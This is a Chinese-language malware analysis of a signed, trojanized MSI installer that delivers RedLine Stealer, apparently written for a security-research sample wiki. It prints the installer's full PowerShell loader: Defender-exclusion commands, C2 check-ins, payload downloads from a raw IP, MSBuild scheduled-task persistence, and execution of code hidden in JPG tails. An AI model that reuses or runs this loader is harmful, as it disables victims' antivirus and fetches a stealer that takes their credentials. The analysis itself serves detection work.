# [sample] RedLine 签名桌面安装包伪装隐写 JPG 载荷样本（EXXXO LIFE MSI · MSBuild 持久化与 Madis.jpg / Meta.jpg 拉取 · db8d4cc2）

* **攻击类型**：其他用户行为诱骗（合法数字签名桌面应用 MSI 安装包捆绑内联 PowerShell 自定义动作与 JPG 尾部隐写载荷加载 / Trojanized Signed MSI + Stego-JPG Loader） · 伪装成基于 NW.js 构建的合法桌面客户端安装包 `EXXXO LIFE` 并携带 `Ranwell Creative Ltd` 有效代码签名，在安装过程借助 Advanced Installer 内联 PowerShell 动作静默添加 Defender 排除项、向 C2 上报杀软指纹、下载 `Madis.jpg` 尾部 `1.04 MB` 载荷写入 MSBuild `.csproj` 计划任务持久化，并内存无文件执行 `Meta.jpg` 尾部 `671 KB` 载荷
* **活跃时间与地区**：2024-08-05 首次捕获（MalwareBazaar 归档） · 面向 Windows 桌面端用户；原档案与公开样本记录未披露具体受害地区、感染数量与涉案金额
* **涉事软件与样本**：
  * **伪装安装包载体**：Windows Installer `.msi` 安装包（`3,449,344` 字节，OLE2 复合文档魔数 `d0cf11e0a1b11ae1`），由 Advanced Installer 打包，对外显示产品名 `EXXXO LIFE`（内含 `EXXXOLIFE.exe`、`EXXXO LIFE.exe` 及 NW.js/Chromium 运行时组件 `nw.dll`、`node.dll`、`ffmpeg.dll`、`dxwebsetup.exe`）
  * **代码签名证书信息（提取自 MSI 数字签名流）**：签名主体 `Ranwell Creative Ltd`（英国 `GB` / `Little Rissington`），签发机构 `SSL.com Code Signing Intermediate CA RSA R1`（有效期 `2024-01-26` 至 `2025-01-24`），时间戳机构 `SSL.com Timestamping Unit 2024 E1` / `SSL.com Timestamping Issuing RSA CA R1`（相关证书链：`http://cert.ssl.com/SSLcom-SubCA-CodeSigning-RSA-4096-R1.cer`、`http://cert.ssl.com/SSL.com-timeStamping-I-RSA-R1.cer`；安装包内嵌微软签名组件携带 `Microsoft ID Verified CS AOC CA 01` 证书）
  * **恶意家族与内部活动标识**：`RedLine Stealer` / `RedLine-StegoJPG-MSI`（MalwareBazaar 归档标签：`msi, Redline, RedLineStealer, signed`；内置 PowerShell 动作包含标识 `$date = "ITHC_07"` 与注册参数 `key=madis_23rfdcsdv&site=Madis_$date`）
  * **状态回传与裸 IP 伪装图片载荷端点（已去活）**：状态上报站点 `hxxp://filemanaager[.]net/`（`?status=reg`、`?status=start`、`?status=install`）；隐写载荷下载地址 `hxxp://193[.]3[.]19[.]108/Madis[.]jpg`（本地落地路径 `C:\ProgramData\steam.jpg`）与 `hxxp://193[.]3[.]19[.]108/Meta[.]jpg`
  * **持久化工程与计划任务**：`%USERPROFILE%\z<8位随机字母>\<8位随机字母>.csproj`；计划任务 `"Chrome-Reporting Task-<8位随机字母>"`（调用 `C:\Windows\Microsoft.NET\Framework\v4.0.30319\Msbuild.exe`）
  * **SHA-256**：`db8d4cc2d61f71408623dc1aa242d874c754a6ba51e53b2514888016a0444fe0`
  * **本地样本总库**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/RedLine-StegoJPG-MSI_db8d4cc2d61f_db8d4cc2d61f71408623dc1aa242d874c754a6ba51e53b2514888016a0444fe0.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/RedLine-StegoJPG-MSI_db8d4cc2d61f7140.msi`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：携带真实商业代码签名的 NW.js 桌面安装包伪装投递

* **行为序列与强迫交互**：
  1. 依据原档案记录，攻击者通过假冒软件下载站点或恶意广告诱导用户下载并运行伪装为常规桌面应用的 Windows `.msi` 安装包（3,449,344 字节）。
  2. 该 MSI 由正规安装包工具 Advanced Installer 封装，对外展示产品名 `EXXXO LIFE` 并内置完整的 NW.js/Chromium 桌面应用组件及 `dxwebsetup.exe`；同时安装包自身携带 `SSL.com` 签发给英国实体 `Ranwell Creative Ltd` 的有效 Authenticode 数字签名及时间戳，用以降低操作系统 SmartScreen 与终端安全软件拦截告警。
* **真实诱骗原话 / 界面文案**：

> **【MSI 安装包表面产品标识与签名发布者信息（静态提取自安装包表结构与签名流）】**
> * `"EXXXO LIFE"`（英语，安装程序显示产品名称与可执行程序名）
> * `"Ranwell Creative Ltd"`（英语，Authenticode 签名证书主体发布者名称）

#### 阶段 2：安装过程静默触发内联 PowerShell 添加 Defender 排除项并上报宿主环境

* **行为序列与强迫交互**：
  1. 用户运行安装程序后，安装包内置模块 `PowerShellScriptLauncher.dll` 的 `RunPowerShellScript` 自定义动作在后台静默启动一段内嵌 PowerShell 脚本（定义活动编号 `$date = "ITHC_07"`）。
  2. 脚本首先强制启用 `Tls12` 协议，并使用反引号打断关键字的方式连续调用 ``Add-MpPrefer`ence``，将扩展名 `"exe"`、`".dll"`、`".cmd"`、`"jpg"`，路径 `"$env:USERPROFILE\.steam"`、`"C:\Windows\System32\Config"`、`"$env:APPDATA"`，以及进程 `"powershell.exe"` 全部加入 Windows Defender 白名单排除区。
  3. 随后脚本访问 `hxxp://filemanaager[.]net/?status=reg&key=madis_23rfdcsdv&site=Madis_ITHC_07` 完成登记，再通过 WMI 采集系统标题（`Win32_OperatingSystem`）、AD 域名（`Win32_ComputerSystem`）与 `root\SecurityCenter2` 下全部 `AntiVirusProduct` 名称，发起 `GET` 请求上报至 `hxxp://filemanaager[.]net/?status=start&av=...&domain=...&os=...`（若服务端返回 `ServiceUnavailable` 则中止退出）。
* **真实诱骗原话 / 界面文案**：原文未披露安装向导界面的附加社工引导话术（上述 PowerShell 动作全程在安装期间后台无声执行）。

#### 阶段 3：裸 IP 下载 `Madis.jpg` 并在 MSBuild `.csproj` 与伪装计划任务中持久化

* **行为序列与强迫交互**：
  1. C2 校验放行后，脚本向境外裸 IP 地址 `hxxp://193[.]3[.]19[.]108/Madis[.]jpg` 发起明文 HTTP 下载请求，将返回文件保存为 `C:\ProgramData\steam.jpg`，绕过针对 `.exe` 或 `.dll` 后缀的边界流量过滤规则。
  2. 脚本并未将 `steam.jpg` 当作图像使用，而是构造一段截取末尾 `1,049,526` 字节（`$blockSize = 1049526`）按 UTF-8 解码并执行 `Invoke-Expression $code` 的 PowerShell 指令，将其转为 UTF-16LE Base64 编码参数（`-EncodedCommand`）。
  3. 随后脚本在 `%USERPROFILE%\z<8位随机字母>\` 下生成合法 MSBuild 工程文件 `<8位随机字母>.csproj`（内嵌 `<Exec Command="powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand ..." />`），并注册且立即触发名为 `"Chrome-Reporting Task-<8位随机字母>"` 的交互式登录计划任务，借助系统合法组件 `Msbuild.exe` 在后台无窗口执行隐写载荷。
* **真实诱骗原话 / 界面文案**：原文未披露面向终端用户的界面提示文案（计划任务名故意伪装为 `"Chrome-Reporting Task-<随机后缀>"` 冒充浏览器遥测组件）。

#### 阶段 4：回传安装完成信号并内存无文件执行 `Meta.jpg` 尾部二阶段窃密体

* **行为序列与强迫交互**：
  1. 持久化任务触发后，脚本再次向 `hxxp://filemanaager[.]net/?status=install` 回报安装就绪状态。
  2. 紧接着脚本直接通过 `System.Net.WebClient.DownloadData` 将第二份裸 IP 伪装图片 `hxxp://193[.]3[.]19[.]108/Meta[.]jpg` 读入内存字节数组，切取文件末尾的 `671,330` 字节（`$blockSize = 671330`）按 UTF-8 还原脚本并通过 `Invoke-Expression` 在内存中直接运行。
  3. 依据 MalwareBazaar 情报归类（`Redline` / `RedLineStealer`）及原档案记录，该二阶段内存解密载荷进一步部署 `RedLine Stealer` 窃取浏览器保存密码、Cookie、VPN 配置及加密货币钱包数据（注：由于 `Madis.jpg` 与 `Meta.jpg` 存放于远端裸 IP 服务器，本地 `.msi` 样本内仅包含下载器脚本，未内置远端图片二进制本体）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **安装包容器与签名层次（实样 `db8d4cc2...msi`，3,449,344 字节）**：
  * 采用 Microsoft OLE2 复合文档封装（Magic `d0cf11e0a1b11ae1`），内部由 Advanced Installer（`AI_BOOTSTRAPPER`、`AI_INSTALLPERUSER`、`PowerShellScriptLauncher.dll`）包裹完整 NW.js 桌面程序资源作为良性壳层。
  * 尾部 `\x05DigitalSignature` PKCS#7 签名流携带由 `SSL.com Code Signing Intermediate CA RSA R1` 签发给 `Ranwell Creative Ltd`（`Little Rissington, GB`）的 Authenticode 证书与 `SSL.com Timestamping Unit 2024 E1` 时间戳，另于内嵌第三方组件流包含 `Microsoft ID Verified CS AOC CA 01` 签名链。
* **实测提取自 MSI 内部偏移 `3,276,730` 的恶意 PowerShell 自定义动作核心代码**：

```powershell
$date = "ITHC_07"
$SS = Get-Random -Minimum 1500 -Maximum 3000
sleep -Milliseconds $SS
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
Add-MpPrefer`ence -ExclusionExtension "exe", ".dll", ".cmd", "jpg"
Add-MpPrefer`ence -ExclusionPath "$env:USERPROFILE\.steam", "C:\Windows\System32\Config", "$env:APPDATA"
Add-MpPrefer`ence -ExclusionProcess "powershell.exe"

$LoadDomen = "http://filemanaager.net/"
Invoke-Web`Request -Uri ("$LoadDomen/?status=reg&key=madis_23rfdcsdv&site=Madis_$date") -UseBasicParsing
$osCaption = (Get-WmiObject -Class Win32_OperatingSystem).Caption
$urlEncodedOsCaption = [System.Net.WebUtility]::UrlEncode($osCaption)
$domain = Get-WmiObject Win32_ComputerSystem | Select-Object -ExpandProperty Domain
$AV = Get-WmiObject -Namespace "root\SecurityCenter2" -Class AntiVirusProduct
$Names = ($AV | ForEach-Object { $_.displayName }) -join ", "
$lnk = "$LoadDomen/?status=start&av=$Names&domain=$domain&os=$urlEncodedOsCaption"
try { $response = Invoke-RestMethod -Uri $lnk -Method GET } catch { if ($_.Exception.Response.StatusCode -eq 'ServiceUnavailable') { exit } }

# 下载 Madis.jpg 并通过 MSBuild .csproj 计划任务持久化执行末尾 1,049,526 字节
$url = "http://193.3.19.108/Madis.jpg"
$outputPath = "C:\ProgramData\steam.jpg"
Invoke-WebRequest -Uri $url -OutFile $outputPath
$command = '$file = ''C:\ProgramData\steam.jpg''; ' +
'$imageBytes = [System.IO.File]::ReadAllBytes($file); ' +
'$blockSize = 1049526; ' +
'$startIndex = $imageBytes.Length - $blockSize; ' +
'$codeBytes = $imageBytes[$startIndex..($startIndex + $blockSize - 1)]; ' +
'$code = [System.Text.Encoding]::UTF8.GetString($codeBytes); ' +
'Invoke-Expression $code;'
...
Register-ScheduledTask -TaskName "Chrome-Reporting Task-$xxx" -TaskPath "\" -InputObject $task
Start-ScheduledTask -TaskName "Chrome-Reporting Task-$xxx"

# 内存拉取并执行 Meta.jpg 末尾 671,330 字节载荷
Invoke-WebRequest -Uri ("$LoadDomen/?status=install") -UseBasicParsing
$imageUrl = "http://193.3.19.108/Meta.jpg"
$webClient = New-Object System.Net.WebClient
$imageBytes = $webClient.DownloadData($imageUrl)
$blockSize = 671330
$startIndex = $imageBytes.Length - $blockSize
$codeBytes = $imageBytes[$startIndex..($startIndex + $blockSize - 1)]
$code = [System.Text.Encoding]::UTF8.GetString($codeBytes)
Invoke-Expression $code
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原有样本档案及本地实样 `RedLine-StegoJPG-MSI_db8d4cc2d61f7140.msi` 静态提取与数字签名解析整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/db8d4cc2d61f71408623dc1aa242d874c754a6ba51e53b2514888016a0444fe0/](https://bazaar.abuse.ch/sample/db8d4cc2d61f71408623dc1aa242d874c754a6ba51e53b2514888016a0444fe0/)（来源池：`live_malwarebazaar`；归档标签：`msi, Redline, RedLineStealer, signed`）
  * **SHA-256**：`db8d4cc2d61f71408623dc1aa242d874c754a6ba51e53b2514888016a0444fe0`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/RedLine-StegoJPG-MSI_db8d4cc2d61f_db8d4cc2d61f71408623dc1aa242d874c754a6ba51e53b2514888016a0444fe0.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/RedLine-StegoJPG-MSI_db8d4cc2d61f7140.msi`
  * **关联本地历史归档路径**：[db8d4cc2d61f71408623dc1aa242d874c754a6ba51e53b2514888016a0444fe0.msi](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/db8d4cc2d61f7140/db8d4cc2d61f71408623dc1aa242d874c754a6ba51e53b2514888016a0444fe0.msi)；[db8d4cc2d61f71408623dc1aa242d874c754a6ba51e53b2514888016a0444fe0.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/db8d4cc2d61f7140/db8d4cc2d61f71408623dc1aa242d874c754a6ba51e53b2514888016a0444fe0.zip)
